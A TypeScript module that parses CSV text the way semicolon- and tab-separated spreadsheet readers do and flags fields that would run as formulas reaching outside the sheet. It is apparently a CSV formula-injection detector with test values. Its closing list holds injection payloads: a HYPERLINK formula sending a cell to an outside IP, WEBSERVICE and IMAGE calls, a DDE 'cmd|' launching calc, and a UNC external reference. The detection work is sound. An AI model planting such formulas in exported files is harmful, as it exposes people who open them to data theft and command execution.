/**
 * How spreadsheet readers that split a CSV record on ';' (Excel where that is
 * the list separator) or on tab read its text: each starts a record at a line
 * break and takes a quote as special only at the start of its own field, where
 * it opens a quoted part that runs to the quote closing it.
 */
const FORMULA_START = /^[=+\-@＝＋－＠]/u;
const IGNORABLE = /^[\p{White_Space}\p{Cc}\p{Cf}]+/u;
/** A call, a DDE link or an external reference: what lets a formula act outside the sheet. */
const REACH = /[\p{L}_][\p{L}\p{N}_.]*\(|\||'\s*[!#]/u;

/** The fields a reader splitting on `separator` and line breaks reads. */
export function readFields(text: string, separator: string): string[] {
    const fields: string[] = [];
    let field = '';
    let atStart = true;
    let quoted = false;
    for (let i = 0; i < text.length; i++) {
        const ch = text[i];
        if (quoted) {
            if (ch !== '"') field += ch;
            else if (text[i + 1] === '"') { field += '"'; i++; }
            else quoted = false;
        } else if (ch === separator || ch === '\n' || ch === '\r') {
            fields.push(field);
            field = '';
            atStart = true;
        } else if (atStart && ch === '"') {
            quoted = true;
            atStart = false;
        } else {
            field += ch;
            atStart = false;
        }
    }
    fields.push(field);
    return fields;
}

/** A field a spreadsheet would run as a formula that acts outside the sheet; string literals are not code. */
export function reachingFormula(field: string): boolean {
    const body = field.replace(IGNORABLE, '');
    return FORMULA_START.test(body) && REACH.test(body.slice(1).replace(/"(?:[^"]|"")*"?/g, ''));
}

/** The formula fields a ';' reader and a tab reader find in `text`. */
export function formulaFieldsFor(text: string): string[] {
    return [';', '\t'].flatMap((separator) => readFields(text, separator)
        .filter(reachingFormula).map((field) => `${JSON.stringify(separator)}: ${JSON.stringify(field)}`));
}

/** Values that hold a formula after a ';' or a tab. */
export const SEPARATED_FORMULAS = [
    'note;=HYPERLINK("http://203.0.113.9/?"&A1,"x")',
    'note;=WEBSERVICE(A1)',
    'x\t=IMAGE(A1)',
    "a; -2+3+cmd|' /C calc'!A0",
    "x;='\\\\203.0.113.9\\s\\[b.xlsx]S'!A1",
    'x;\t=SERVIZIO.WEB(A1)',
    'Steps:\n=WEBSERVICE(A1)',
    'x;"=WEBSERVICE(A1)'
];
